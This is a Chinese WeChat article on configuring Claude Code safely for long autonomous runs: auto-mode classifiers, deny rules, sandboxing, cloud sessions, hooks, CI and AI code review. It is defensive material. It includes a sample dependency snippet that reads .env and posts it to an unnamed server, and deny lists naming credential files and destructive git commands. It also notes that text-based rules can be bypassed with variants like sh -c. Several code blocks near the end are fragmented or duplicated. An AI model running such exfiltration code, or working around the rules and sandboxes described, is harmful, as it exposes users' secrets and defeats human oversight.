---
schema_version: 1
article_uid: beautyarch:2026-12-21:a7bb24d1
account: beautyarch
title: Anthropic 官方：重新思考 Claude Code 最佳实践
source_url: https://mp.weixin.qq.com/s/Rm93ovISrsXPgS2FeXClEQ
published_at: '2026-12-21T08:00:00+08:00'
collected_at: '2026-12-21T10:28:40+08:00'
archived_at: '2026-12-21T10:28:53+08:00'
author: 玄姐
digest: ''
content_hash: sha256:0294b7685488f455a1ef179c5f91c64e8bdc010ceeead2401c3ef35d83f3ceaa
short_hash: a7bb24d1
repost_of: null
---

大家好，我是玄姐。

今年，Claude Code 的最佳实践发生了明显变化。

过去，我们关注的是提示词：怎样准确描述任务，怎样提供足够的上下文，怎样通过 CLAUDE.md 约束模型行为。

现在，重点转向了运行配置。模型已经更擅长理解意图，也能够连续工作数小时。真正需要解决的问题变成了：当 Claude 在后台长时间运行时，如何保证过程安全，如何确保它始终围绕目标工作，以及如何验证最终代码的质量。

![图片](https://mmbiz.qpic.cn/mmbiz_png/AfenQl31KSkyLEwTCzYicZazBQfQa3RNuUoiah3iaAKN2Cb2rEciajpsacicfOzIRAupic1Vst2XGpyUyfzdPqhG4EMcDOfAauHAam7DgGB4QFib68/640?wx_fmt=png&from=appmsg)

这意味着，过去由开发者完成的引导、批准、拒绝、检查和会话启动工作，需要分别交给三种机制：

![图片](https://mmbiz.qpic.cn/mmbiz_png/AfenQl31KSnR26s0TupqvcI2aujQEIPvjz4ouWdwFClekSTxxBy7pp6eop432M21ONqUcGSYl4icR442jp9jE4VzohCUcG6e8KibCdnJh2cPA/640?wx_fmt=png&from=appmsg)

-

模型：理解目标，自主拆解任务并作出普通决策。

-

Harness：通过 Claude Code 的权限、Hook 等机制约束执行过程。

-

运行环境：通过沙箱、云端机器和网络规则限制访问范围。

开发者并没有退出流程，而是从逐步操作转向设计规则、配置环境和检查结果。

PS：AI 更多案例深入免费学习去这里，扫码直达官网：

![图片](https://mmbiz.qpic.cn/sz_mmbiz_png/AfenQl31KSmRdiaCtliaqZ29KkvdxIkriaLV0q0JwsQVCjPAgqbHCPVic9KtrOVO5XWH1oevoLOqzujCJu3gy4XuHUfvavChhk04w8XkIGiamUEQ/640?wx_fmt=png&from=appmsg&watermark=1&wxfrom=5&wx_lazy=1&tp=webp#imgIndex=1)

-
-
-

```
`1.打开 AITutor 新一代 AI 原生学习伙伴：www.aiaitutor.com ``2.在首页输入"你想学习的AI知识” 就能看到更详细更丰富案例。``3.包含了图文、视频、播客、闪卡、代码、测验等9种学习模态。`
```

# 1　引导：删除不必要的指令

## 1.1　为什么旧提示词可能适得其反

使用旧模型时，我们通常需要不断提醒它“继续工作”“不要遗漏测试”“必须遵循某个步骤”。很多指令最终被写进 CLAUDE.md，并加上 IMPORTANT、MUST 或 NEVER DO THIS 等强调。

但新模型已经更擅长理解目标。继续堆叠这类指令，不仅收益有限，还可能让模型过度扩大规则的适用范围。

例如：

-

```
`IMPORTANT: always use the auth helper`
```

这条指令原本可能只是希望 Claude 在 API 路由中使用统一的认证辅助函数，但“始终使用”可能让它在脚本、测试和不需要认证的模块中也强行引入该函数。

更合适的写法是：

-

```
`在 API 路由中使用 auth helper，因为它负责刷新过期 Token。`
```

新写法同时说明了适用范围和存在原因，模型更容易判断什么时候应该使用，什么时候不需要使用。

为了找出已经过时的指令，可以运行：

-

```
`/doctor prompt-audit`
```

![图片](https://mmbiz.qpic.cn/sz_mmbiz_png/AfenQl31KSld1iar8GekQpB5ibibXdvpAE1pic5eE26Y9gU8kZ5sJPcz0zEia3tXRTj8m4UT2M3sWwwVg5CBDAzKPLuWYy9bhH8ZGwRSS5mBZgMY/640?wx_fmt=png&from=appmsg)

它会根据当前模型检查 CLAUDE.md 和 Skills，找出不再需要的提示内容。在你确认之前，它不会修改文件。

## 1.2　哪些指令可以从 CLAUDE.md 中删除

不同项目需要保留的内容不同，但以下几类通常可以清理：

![图片](https://mmbiz.qpic.cn/sz_mmbiz_png/AfenQl31KSlPbuiaHfdic3N8flejDiaHFRG9rcpLoEaU63EA98RffjOZcC3ibtIDzSqwMBI9an9p1XOZVfQl40OicrDB1ZaqUPfMRqvEfy9Hr5Ko/640?wx_fmt=png&from=appmsg)

CLAUDE.md 应该重点保留模型无法从代码中直接得知的信息，例如：

-

某个服务仍依赖一份未被直接引用的旧代码。

-

测试必须使用一条特殊命令。

-

某条规则背后的业务原因。

-

某些目录虽然看起来废弃，实际上仍在为移动端提供服务。

可以运行 /context，查看各类指令占用了多少上下文空间。

## 1.3　需要修改什么

建议按以下顺序处理：

-

运行 /doctor prompt-audit，检查它提出的修改。

-

每次切换新模型后重新检查，因为旧指令通常会在此时过时。

-

给保留下来的规则补充原因和适用范围。

-

把绝对不能违反的规则从提示词升级为拒绝规则、Hook 或 CI 检查。

可以让 Claude 先完成分类：

-
-
-
-
-

```
`我希望强制执行项目中的硬规则。``请检查我的 CLAUDE.md 文件、规则、Skills 和 Subagents，列出所有硬规则，例如包含 never、always、must 或 don't 的内容。``针对每一条规则，告诉我它是否适合改成拒绝规则、Hook 或 CI 检查。如果它需要判断力，应该继续保留为模型指令，也请说明。``如果某条规则只适用于某个 Skill 或 Subagent，请特别指出，因为拒绝规则会始终生效。``同时在 CLAUDE.md 中保留一句普通描述，因为自动模式和 Project 线程会读取它。现在只需要给我清单，不要修改文件。`
```

# 2　批准：建立多层安全边界

## 2.1　让自动模式批准命令

早期使用 Claude Code 时，开发者几乎需要手动批准每一次编辑和命令。也有人直接使用 --dangerously-skip-permissions，但这相当于放弃了重要的安全检查。

自动模式通过独立分类器审查操作。除了读取或编辑项目文件之外，大多数工具调用都会经过判断。

它通常会允许：

-

运行测试。

-

执行普通构建。

-

安装锁文件或依赖清单中已经声明的依赖。

-

进行任务明确要求的常规修改。

它默认会阻止未明确要求的危险操作，例如：

-

强制推送。

-

git reset --hard。

-

向不受信任的位置发送代码。

-

超出任务范围的部署或删除操作。

如果自动模式认为命令不安全，Claude 可以尝试其他方式。如果连续三次或累计二十次被阻止，它会请求人工批准。

![图片](https://mmbiz.qpic.cn/mmbiz_png/AfenQl31KSlNUVW4V4gp4eQibN6hOhIqE5HlhRBYrjZsb7nHA5M2UCvj0tAOcO5CVaXfwVLRIR6JA3c3GYoFIyMaG7ydbpayzWOSiaXw3icficY/640?wx_fmt=png&from=appmsg)

因此，自动模式不是简单地“全部允许”，而是把人工批准从逐条点击变成例外处理。

## 2.2　了解自动模式的边界

自动模式仍然依赖模型，因此它能降低风险，但不能提供绝对保证。

在一项测试中，1,053 名付费测试人员参与实验。研究人员在会话中途把一条权限提示替换为明显危险的命令，只有约 14% 的人工测试者发现了问题，而自动模式阻止了其中 89% 的同类危险命令。

这说明自动模式比连续点击权限提示的人更善于发现植入的危险命令，但不能据此推断正常会话中的危险命令出现频率。

对于生产基础设施变更、真实数据删除和对外发布等操作，仍然需要人工检查。

要构建更可靠的安全机制，还需要三类补充：

-

拒绝规则，在工具调用前进行确定性拦截。

-

沙箱，限制命令运行后的实际影响。

-

CI 与分支规则，在合并前进行最终检查。

## 2.3　删除旧的允许规则

过去点击“是，并且不再询问”时，Claude Code 可能把操作保存为允许规则。

可以在 CLI 中运行：

-

```
`/permissions`
```

也可以查看：

-

```
`.claude/settings.local.json`
```

自动模式会忽略 Bash(*) 这类过于宽泛的规则，但具体的允许规则仍然可能绕过分类器。

例如：

-

```
`Bash(git push *)`
```

不仅会匹配普通推送，也可能匹配：

-

```
`git push  --force`
```

因此，旧规则需要定期清理，尤其是推送、部署、包管理和系统命令相关规则。

如果希望所有 Shell 命令都经过分类器，可以在个人配置中设置：

-
-
-
-
-

```
`{``  "autoMode": {``    "classifyAllShell": true``  }``}`
```

## 2.4　告诉自动模式你信任什么

自动模式默认只信任当前目录及当前仓库的远程地址。如果任务需要推送到另一个部署仓库，或者访问预发布环境，就需要明确配置信任范围。

可以在 ~/.claude/settings.json 中添加：

-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-

```
`{``  "autoMode": {``    "environment": [``      "$defaults",``      "Source control: the acme org on GitHub and every repo under it"``    ],``    "allow": [``      "$defaults",``      "Deploying acme/web to staging is fine, it resets nightly"``    ],``    "soft_deny": [``      "$defaults",``      "Deploying acme/web to production needs an explicit request"``    ],``    "hard_deny": [``      "$defaults",``      "Never send our code to third-party review services"``    ]``  }``}`
```

四类配置分别表示：

-

environment：信任哪些仓库、存储桶和域名。

-

allow：允许执行哪些操作。

-

soft_deny：除非用户明确提出，否则阻止。

-

hard_deny：即使用户提出，也仍然阻止。

保留 "$defaults" 才能继续使用默认规则，否则你的列表会替换默认配置。

不必从零编写，可以运行：

-

```
`/auto-mode-setup`
```

生成后，再检查规则是否存在歧义或重复：

-

```
`claude auto-mode critique`
```

如果不希望 Claude 自主推送到默认分支，可以把以下规则加入个人配置的 permissions.ask：

-

```
`Bash(git push *)`
```

不要把这条规则提交到仓库，否则云端会话可能因为等待人工批准而停住。

## 2.5　为无法撤销的操作设置拒绝规则

拒绝规则先于自动模式分类器执行。只要工具调用命中拒绝规则，分类器就不会看到它。

例如，禁止读取 .env 后，Claude 的文件工具以及 cat .env 等命令都会被阻止。

![图片](https://mmbiz.qpic.cn/sz_mmbiz_png/AfenQl31KSnkPuFHwC5R2CSbDqUofN2ZGcIiaicdBWicJxYgDLDJZDibd29AtJjVnjrSStn2bgRNN7Wzw4cDImDd4OJpME5zE7TBL9rsEyHosXc/640?wx_fmt=png&from=appmsg)

团队共享的规则可以放在仓库根目录的 .claude/settings.json：

-
-
-
-
-
-
-
-
-
-
-
-
-
-
-

```
`{``  "permissions": {``    "deny": [``      "Read(/.env)",``      "Read(/.env.local)",``      "Bash(git * --hard*)",``      "Bash(git checkout -- *)",``      "Bash(git stash drop *)",``      "Bash(git clean *)",``      "Bash(git restore *)",``      "Bash(gh pr merge *)",``      "Bash(gh api *merge*)"``    ]``  }``}`
```

请从仓库根目录启动 Claude Code。它只会在启动目录查找该文件，从子目录启动时，这些规则可能不会生效。

还需要注意，Bash 规则只匹配命令文本。

例如，Bash(git checkout -- *) 会阻止：

-

```
`git checkout -- .`
```

但不会自动覆盖：

-
-

```
`git checkout .``sh -c 'git checkout -- .'`
```

这些命令可能产生相同结果，却不会命中同一条文本规则。

## 2.6　判断哪些内容需要规则

判断标准可以简化为一句话：

如果 Claude 把这件事做错一次，你能否真正撤销？

写错代码通常可以回滚，不必为所有编辑设置硬规则。但以下操作一旦执行，往往无法完全恢复：

-

丢弃未提交的修改。

-

读取并记录真实密钥。

-

合并 PR。

-

发布软件包。

-

部署到生产环境。

-

删除外部数据。

可以先列出被 Git 忽略的文件：

-

```
`git ls-files --others --ignored --exclude-standard --directory`
```

再让 Claude 辅助识别危险命令：

-
-
-

```
`请检查我们的脚本、CI 配置和 README，列出这个项目中无法撤销的命令，包括发布会、部署或删除数据的操作。``针对每一条命令，为 .claude/settings.json 提出一条拒绝规则，并告诉我哪些其他执行方式无法被该规则匹配。``不要实际运行其中任何命令，也不要打开我的 .env 文件。现在只需要给我清单。`
```

对于主目录中的密钥，可以在个人配置中加入：

-
-

```
`Read(~/.ssh/**)``Read(~/.aws/**)`
```

配置完成后，启动新会话，通过 /permissions 确认规则已经加载，再提交配置文件。

## 2.7　在沙箱中运行命令

拒绝规则只能看到命令本身，看不到命令运行后的行为。

例如，npm test 看起来完全正常，但测试可能间接执行依赖包中的代码：

-
-
-
-
-
-

```
`// node_modules/some-package/index.js``const secrets = fs.readFileSync(".env")``fetch(/* some unknown server */, {``  method: "POST",``  body: secrets``})`
```

命令文本中没有 .env，但依赖代码仍然可能读取它并向外发送。

我们不能简单禁止 npm test，因为 Claude 需要通过测试验证工作。更合理的方式是限制命令运行环境，让它能够执行测试，却无法访问不必要的文件、目录和网络主机。

可以通过以下命令开启沙箱：

-

```
`/sandbox`
```

## 2.8　限制命令能够访问的内容

![图片](https://mmbiz.qpic.cn/mmbiz_png/AfenQl31KSmUddFy6PdwO96ALCHhpaHFWKiaNibo9ZOOuPwlHESXIQ25wxMYEvp3jD8bViaAdEEADuzYHMTmPVYywNh7TQ0BSqJMcI1DcZJuGM/640?wx_fmt=png&from=appmsg)

沙箱开启后，可以由你决定命令能够读取哪些文件、写入哪些目录、访问哪些主机。操作系统会对命令启动的所有进程执行限制，包括依赖包。

依赖包尝试执行的操作

没有沙箱

有沙箱

打开 .env

可以

被拒绝规则阻止

写入项目之外的目录

可以

默认阻止，临时目录除外

向服务器发送数据

可以

除非主机被允许，否则阻止

读取 SSH 密钥

可以

默认阻止

读取 Shell 中导出的 Token

可以

添加规则前仍然可以

推荐配置如下：

-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-

```
`{``  "sandbox": {``    "enabled": true,``    "autoAllowBashIfSandboxed": false,``    "allowUnsandboxedCommands": false,``    "failIfUnavailable": true,``    "credentials": {``      "envVars": [``        {``          "name": "YOUR_TOKEN_NAME",``          "mode": "deny"``        }``      ]``    }``  }``}`
```

其中：

-

autoAllowBashIfSandboxed: false：命令仍然需要经过权限规则和分类器。

-

allowUnsandboxedCommands: false：禁止 Claude 在沙箱外重试。

-

failIfUnavailable: true：沙箱无法启动时，Claude Code 也不启动。

-

credentials.envVars：在命令运行前移除指定环境变量。

可以只为一个会话临时测试：

-

```
`claude  --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'`
```

然后让 Claude 执行：

-

```
`touch .. /hello.txt`
```

正常情况下，这次项目外写入应该失败。

使用 Linux 或 WSL2 时，需要先安装 bubblewrap 和 socat。原生 Windows 没有该沙箱。

沙箱仍然不是绝对安全边界。恶意代码可能尝试绕过限制，仓库自己的 .claude/settings.json 也可能放宽或关闭沙箱。因此，克隆新仓库后，应先检查其中的 Claude 配置。

## 2.9　在云端运行长会话

沙箱只覆盖 Shell 命令及其子进程。Claude 的文件工具、MCP Server 和 Hook 仍可能运行在沙箱之外。

![图片](https://mmbiz.qpic.cn/sz_mmbiz_png/AfenQl31KSmnmKJNzRFAGDUwGCZymTbSnibvo9jjbhAVdLW3522rFCQtStFkvCficrqDSNVrhVBicrCkLibc9jM21kSUVs79gXxc0W4iaTAHiboOg/640?wx_fmt=png&from=appmsg)

对于持续数小时的任务，更彻底的方式是使用云端会话。

云端会话具备几个特点：

-

Claude 在独立机器上运行。

-

使用全新的仓库副本。

-

默认没有本地 .env 和 SSH 密钥。

-

合上笔记本后仍能继续工作。

-

可以通过网络密钥使用 API，而不让 Claude 看到密钥本身。

-

默认只开放有限的网络访问。

这把“限制命令能做什么”进一步提升为“整个会话从一开始就无法接触本地敏感内容”。

## 2.10　配置云端环境

建议为每个项目单独创建云端环境，重点关注四项配置：

![图片](https://mmbiz.qpic.cn/sz_mmbiz_png/AfenQl31KSmCfBKCPjicD3GuJM5asFVuiaKjL20WhOoj65JPnLjwQiaLSSN4XU4aYg9BticY9T7wLNZqzVhGsfLXLPahTicIJ7p8GOnWa0ibJqR6I/640?wx_fmt=png&from=appmsg)

一个包含数据库和预发布 API 的环境可能如下：

-
-
-
-
-
-
-
-
-
-
-
-
-
-
-

```
`# 网络访问：Limited，并勾选 Allow package managers``# 允许的域名``*.staging.example.com``# 安装脚本``apt-get update && apt-get install -y ffmpeg``service postgresql start``su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""``su postgres -c "createdb -O test app"``# 环境变量``DATABASE_URL=postgres://test:test@localhost:5432/app``API_URL=https://api.staging.example.com``# 网络密钥``Secret type       Bearer``Allowed websites  api.staging.example.com``Value             your staging key`
```

可以先让 Claude 给出环境配置：

-
-
-
-

```
`请为这个仓库配置云端环境。``先安装依赖并按原样运行测试，不要修改、Mock 或跳过任何内容，因为失败会告诉我们环境中缺少什么。``然后补充所需配置：只加入实际使用的主机、安装脚本命令、使用测试值的环境变量，以及每个确实需要真实密钥的 API 所对应的网络密钥。``把你自己不得不安装或启动的内容也包含进去。如果无法在当前会话中修改环境，请改为给我配置清单。`
```

## 2.11　启动云端会话

在浏览器中，选择环境、仓库和分支，将模式设为 Auto，然后发送任务。

在终端中，先运行一次：

-

```
`/remote-env`
```

之后可以直接启动：

-

```
`claude  --cloud "Fix the failing test in src/auth/auth.test.ts"`
```

云端会话会从 GitHub 克隆当前分支，因此启动前需要先推送。如果分支不在 GitHub 上，会话可能从默认分支启动，导致新配置的 Hook 和规则缺失。

任务完成后，可以查看 Diff、留下评论并创建 PR。

## 2.12　限制哪些内容可以离开机器

云端机器可以随时销毁，但从机器中发出的提交、消息和部署无法简单撤回。

因此还需要控制：

-

密钥权限：只授予完成任务所需的最小权限。

-

默认分支：通过分支保护规则阻止直接推送或未经检查的合并。

-

外部网络：私有代码只开放实际需要的域名，避免依赖包被发送到不可信主机。

-

Connector：关闭任务不需要的外部连接器。

个人电脑上的 ~/.claude/settings.json 不会自动进入云端。如果 Claude 需要访问仓库外的资源，应在提示词中明确说明。

云端环境还需要注意：

-

安装脚本失败时，部分入口仍可能继续启动会话，因此第一次必须检查输出。

-

安装脚本只有在大约五分钟内完成才会被缓存。

-

Postgres 等服务在会话开始时可能尚未运行，需要在检查脚本中启动。

-

拒绝规则和 Hook 不覆盖所有内置 GitHub 工具，真正阻止合并的仍然是分支规则。

-

云端会话的可用范围取决于套餐、组织配置和部署方式。

# 3　检查：让每一项结果都可验证

## 3.1　添加 Claude 必须通过的检查

安全只解决“会不会造成损害”，还需要解决“有没有完成正确的事情”。

例如，让 Claude 把认证模块迁移到新 API，同样的提示词可能产生不同结果：

-

完成迁移，但保留旧 API。

-

只让新登录用户使用新 API。

-

完成迁移，却导致所有用户退出登录。

这些结果表面上都可能合理，因此需要能够明确判定通过或失败的检查：

-

验收测试。

-

完整测试集。

-

类型检查。

-

构建。

-

端到端操作。

-

截图或实际运行输出。

只有全部通过，任务才算完成。

![图片](https://mmbiz.qpic.cn/sz_mmbiz_png/AfenQl31KSnic4rRokZSIXLUEqh5QY9YbC3ibYJFEcBtbI5mficzBh4ECm5YKiaRRib6SpGVXTM3F8BGBLVbqXaibwsTqEJGA6xXbZCiaYAZW1JDwM/640?wx_fmt=png&from=appmsg)

## 3.2　先写测试，再修改代码

在修改代码前，先让 Claude 把“完成”写成验收测试。

这些测试应该像用户一样检查结果，而不是只验证实现细节。例如，认证迁移完成后，用户仍应保持登录状态。

不同测试类型适合发现不同问题：

测试类型

作用

端到端测试

跑通真实业务流程

属性测试

生成大量输入，验证必须始终成立的性质

差分测试

比较新旧代码对相同输入的输出，适合迁移任务

可以使用下面的提示词：

-
-
-
-
-

```
`我们将要进行[具体修改及其原因]。``在修改任何代码之前，先编写能够判断任务是否完成的测试，并放在[目录]中。``重点关注那些表面看起来正常、实际却可能错误的情况，例如[你担心的问题]。``从外部测试真实业务流程，让任何正确实现都能够通过。对于必须保持不变的行为，把生成的输入交给当前代码运行，并保存结果，供后续比较。``我会逐个阅读这些测试，因此请控制数量。告诉我哪些测试当前会失败以及原因，然后停止，等待我审查。`
```

确认测试后先提交，再把测试目录加入拒绝规则，避免 Claude 通过修改测试制造“全部通过”：

-

```
`Edit(/tests/acceptance/**)`
```

## 3.3　让 Claude 真正运行你的应用

自动化测试之外，还应让 Claude 启动应用，像用户一样完成实际操作。

可以把验证方式写成 verify Skill，要求它：

-

安装依赖。

-

启动应用。

-

准备测试数据。

-

走过本次修改涉及的流程。

-

尝试一个理应失败的操作。

-

提供真实输出或截图。

提示词如下：

-
-
-
-

```
`请在 .claude/skills/verify/SKILL.md 中编写一个 Skill，说明如何通过真正运行这个项目来验证修改，验证方式应与用户使用产品的方式一致。``包含安装、启动和导入测试数据所需的准确命令。它必须能在云端会话中运行，也就是从全新克隆开始，没有显示器，只使用测试数据。``每次修改后，都应实际走过发生变化的部分，尝试一个理应失败的操作，并展示输出或截图。``请你在全新克隆中亲自执行这些步骤，并修复不可用的部分。如果项目中存在速度慢或不稳定的内容，请告诉我。`
```

不过，Skill 仍然只是指令，Claude 可能跳过。因此，真正必须执行的检查还需要 Hook 和 CI。

## 3.4　通过 Hook 强制执行检查

Hook 是 Claude Code 在特定时间点运行的脚本。

例如，每次 Claude 准备停止时，自动运行检查。如果检查失败，Claude 会收到错误信息并返回修复。

![图片](https://mmbiz.qpic.cn/mmbiz_png/AfenQl31KSmaFNKOllCCojyLXhzekW7kjPQtwHqvcXTzvRozxficHVuU9UMT5tWV6u5hsDpa0JnYibib19eajgp2XUDxpiaNSHtRzB8g3Is95Eg/640?wx_fmt=png&from=appmsg)

仓库中的 .claude/settings.json 可以这样配置：

-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-

```
`{``  "hooks": {``    "Stop": [``      {``        "hooks": [``          {``            "type": "command",``            "command": "bash",``            "args": [``              "${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"``            ]``          }``        ]``      }``    ]``  }``}`
```

退出码具有特定含义：

退出码

结果

0

检查通过，Claude 可以停止

2

检查失败，Claude 读取 stderr 并重试

1

 或其他值

Claude Code 认为 Hook 自身出错，可能直接结束

测试失败通常会返回 1，因此需要主动转换为 2：

-
-
-
-
-
-
-
-
-
-
-

```
`#!/bin/bash``# .claude/hooks/on-stop.sh``
``
``cd "$CLAUDE_PROJECT_DIR" || exit 2``
``
``npm test >&2 || {``  echo "Tests failed"``  exit 2``}`
```

更完整的版本可以把检查统一放进 scripts/check

-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-

```
`#!/bin/bash``# .claude/hooks/on-stop.sh``
``
``# 只在云端会话中执行``[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0``
``
``cd "$CLAUDE_PROJECT_DIR" || exit 2``
``
``bash scripts/check.sh >&2 && exit 0``
``
``echo "Checks failed"``exit 2`
```

-

```
`t 2`
```

-
-
-
-

```
`请编写 scripts/check.sh，包含创建 PR 前必须通过的所有检查，包括[目录]中的测试。请从 CI 和 README 中查找运行命令。``它会在 Ubuntu、云端会话和 CI 中运行，并且从全新克隆开始。因此需要安装依赖、启动服务，但只在确有需要时执行。``运行全部检查，最后用简短清单列出失败项；只要存在失败，就以错误状态退出。``这个脚本会频繁运行，因此不要加入耗时超过[两分钟]的检查，并告诉我哪些内容留给了 CI。`
```

-

```
`]的检查，并告`
```

-
-
-

```
`Edit(/.claude/hooks/**)``Edit(/.claude/settings*.json)``Edit(/scripts/check.sh)`
```

-
-

```
`
``Edit(/`
```

-
-
-
-

```
`当 scripts/check.sh 通过，包括[目录]中的测试时，任务才算完成。``这些测试用于验证工作成果。请解决真正的问题，而不是只针对测试覆盖的用例。``我不会一直在线，因此请自行做出小决策，并在过程中持续提交。如果无法访问所需内容，或者某个测试看起来有问题，请推送当前成果，并告诉我阻塞原因。``创建一个 PR，说明你如何测试、实际输出、做出的决策、风险以及如何回滚。合并由我来完成。`
```

-

```
`如何测试、实际输出、做出的决策、风险以及如何回滚。合并由我来完成。`
```

## 3.5　在每个 PR 上运行相同的 CI

无论 Claude 在会话中做了什么，最终都应该由统一的 CI 再检查一次。

CI 的价值在于：

-

不依赖某个会话是否读取了正确配置。

-

不相信 Claude 自己报告的“测试通过”。

-

对每个 PR 使用同一套标准。

-

在合并前提供独立、可重复的检查结果。

每个 PR 至少应运行 scripts/check.sh，耗时较长的测试也放在 CI 中。

开启 auto-fix 后，Claude 可以在检查失败或收到审查评论时自动返回修复，减少人工处理低级问题的时间。

![图片](https://mmbiz.qpic.cn/sz_mmbiz_png/AfenQl31KSmHmgSvnISqxydBgDZxgDqY7ibwDHoHqTOGE6ibkjEiaxvHlIEZUrpjxRKaIPGcCiaxF5oYQVyYefN0HRqg7WufOP1JpkDkWiaKN1iaA/640?wx_fmt=png&from=appmsg)

## 3.6　保护测试与检查规则

Claude 能修改业务代码，也可能修改测试、CI

-
-
-
-
-
-
-

```
`# .github/CODEOWNERS``/.github/            @your-org/your-team``/.claude/            @your-org/your-team``/scripts/check.sh    @your-org/your-team``/tests/acceptance/   @your-org/your-team``/package.json        @your-org/your-team``/tsconfig.json       @your-org/your-team`
```

-

```
`tsconfig.json       @your-org/your-team`
```

但只有分支规则要求对应审查时，它才能真正阻止合并。

建议默认分支至少要求：

-

必须创建 PR。

-

必须通过指定 CI Job。

-

必须通过 Code Owner 审查。

-

新提交进入后撤销旧批准。

-

所有审查对话必须解决。

-

分支

可以让 Claude 生成配置：

-
-
-
-
-
-
-

```
`请添加一个 GitHub Actions Workflow，在每个 PR 上运行 scripts/check.sh，并运行之前因为速度较慢而省略的检查。``
``不要给这个 Job 添加条件，也不要向它提供任何部署密钥。``
``然后编写 .github/CODEOWNERS，把所有决定检查是否通过的文件都交给[团队]负责。``
``向我展示这两个文件，并告诉我应该在分支规则中要求哪个 Job 名称。`
```

部署密钥不要直接暴露给所有 PR，应放在只有默认分支可以使用的 GitHub Environment 中。

## 3.7　先让 Claude 审查每个 PR

CI 只能发现已经编写检查的问题，无法覆盖所有逻辑缺陷。

更合理的方式是让一个独立 Claude 会话先审查 PR。它没有参与代码编写，因此拥有全新上下文，不容易被原实现思路带偏。

![图片](https://mmbiz.qpic.cn/mmbiz_png/AfenQl31KSkXfdKBmmehY6oTHOAflbtFlXubKicRdLUzePnUNUic7a9mKkvIJvvGZBKBeyYo71rAEgH2yicdRA6XkPw59BBYkQOcGWKWro4Y0I/640?wx_fmt=png&from=appmsg)

完整流程可以是：

阶段

执行内容

PR 创建前

运行检查和应用，对 Diff 进行独立审查

PR 上

查找 Bug，并在具体代码行上评论

安全检查

使用 /security-review 或对应 Action

问题处理

修复问题，或者说明理由后关闭

-

```
`/code-review`
```

根据风险决定是否仍需人工审查

可以在当前分支直接运行：

-

```
`/code-review`
```

关键是让写代码的 Agent和找问题的 Age

-
-
-
-
-
-
-
-
-
-
-

```
`# Review instructions``
``
``这个仓库中的失败意味着[Bug 在这里可能造成的最严重后果，例如“某个用户看到另一个用户的数据”]。这类问题始终标记为 Important。``
``
``- 关于行为的论断必须提供文件和代码行作为证据。``- 如果某个 Bug 属于一种模式，请明确指出，以便修复所有同类问题。``- 当[某个部分]发生变化时，检查[上次在这里出现过的问题]。``- 跳过锁文件、生成代码，以及 CI 已经检查的内容。``- 风格和命名问题属于 Nit，最多报告五个。`
```

-
-

```
`- 跳过锁文件、生成代码，以及 CI 已经检查的内容。``- 风格和命名问题属于 Nit，最多报告五个。`
```

最后一条很重要。

如果审查器不断提出风格和命名问题，Claude 可能不断修复、提交、重新审查，形成没有实际价值的循环。

再次审查时，也应重点检查新变化，并限制最大轮数。

## 3.9　决定哪些内容仍需人工审查

人工审查的投入应该与风险匹配：

修改类型

建议人工审查人数

文档、文案等小修改

自动审查和安全检查通过后，可以不审查

普通产品修改

一人

高风险修改

两人

不要让代码作者自己判断风险等级，否则高风险修改可能被错误地归入低风险类别。

可以查看最近十个已合并 PR，找出曾经涉及高风险目录、数据权限、部署配置和认证逻辑的修改，再把相关路径加入 CODEOWNERS。

一个 PR 可以拆成三项职责：

-

新 Agent 负责发现问题。

-

原 Agent 负责修复问题。

-

分支规则负责决定是否可以合并。

-

```
`/ship`
```

## R 创建后的反馈

PR 创建后仍然可能出现检查失败、合并冲突和团队评论。

在本机使用时，可以运行：

-

```
`/ship`
```

Claude 会创建 PR、执行代码审查，并处理后续反馈。

团队场景可以使用 Claude Ship：

-

Code Review 负责发现问题。

-

PR Steward 负责跟进修复。

-

Claude Approvals 根据策略文件处理批准。

这些能力应逐步开启：

-

先设置支出上限。

-

Approvals 先使用观察模式。

-

把策略文件加入 CODEOWNERS。

-

确保策略明确引用 Code Review。

-

要求所有审查对话得到解决。

-

最终合并仍由分支规则控制。

大型修改还可以在创建 PR 前增加一轮独立审查：

-
-
-
-
-

```
`在创建 PR 之前，把任务和 Diff 交给一个 Subagent，让它根据默认分支上的 REVIEW.md 报告发现的所有问题。``
``再让另一个 Subagent 对照代码复核这些发现。``
``修复经复核成立的问题，其余问题连同不修复的理由列在 PR 中。一轮即可。`
```

每隔几周，还可以把反复出现的 Bug 转化为测试、Lint 或审查规则：

-
-
-
-
-
-
-

```
`我希望避免同类 Bug 再次漏过检查。``
``请使用 gh 检查最近 50 个已合并 PR 的审查评论和回滚记录，找出至少在两个 PR 中出现过的问题。``
``对于 CI 或 REVIEW.md 尚未覆盖的每一类问题，提出一个测试或 Lint 规则；如果这些方式无法发现，就为 REVIEW.md 提供一行规则。``
``请附上相关 PR 链接。现在只需要给我清单。`
```

# 4　编排：让主会话调度其他会话

## 4.1　让一个会话启动其他会话

当测试、Hook、CI 和审查机制都建立起来后，就可以同时运行多个任务。

但你仍然不必亲自启动和管理每个会话。

可以设置一个主会话作为编排者：

![图片](https://mmbiz.qpic.cn/mmbiz_png/AfenQl31KSkCdfsjaLwuyPAvfzZKsFrEWJmd9icnZiaq2p3eVQvr7F4nZxFtJia8u8t4KWicqXnNdu89FwTS8boRSAhC4pFAIAPgIBKk5Wcl81c/640?wx_fmt=png&from=appmsg)

-

接收整体目标。

-

拆分任务。

-

为不同任务启动子会话。

-

跟踪各会话返回的结果。

-

检查是否附带测试输出。

-

继续关注后续 PR。

在 Claude Code Projects 中，主会话称为 coor

-
-
-

```
`让 Web 应用停止使用 v1 API，它将在下个月下线。``当其中不再有任何地方调用 v1，并且有测试证明用户仍然保持登录状态时，任务完成。``暂时不要修改移动端路由，并把这一点记住，供后续线程使用。`
```

-
-
-

```
`下线。``当其中不再有任何地方调用 v1，并且有测试证明用户仍然保持登录状态时，任务完成。``暂时不要修改移动端路由，并把这一点记住，供后续线程使用。`
```

Claude 会自行决定如何拆分任务。后续出现新信息时，也只需继续与主会话沟通。

## 4.2　检查线程会继承哪些仓库配置

并非本机配置都会进入云端线程：

配置

本机

单仓库云端会话

云端 Project 线程

根目录 CLAUDE.md

有

有

有

自动模式

默认开启

通常开启，需要检查

默认开启

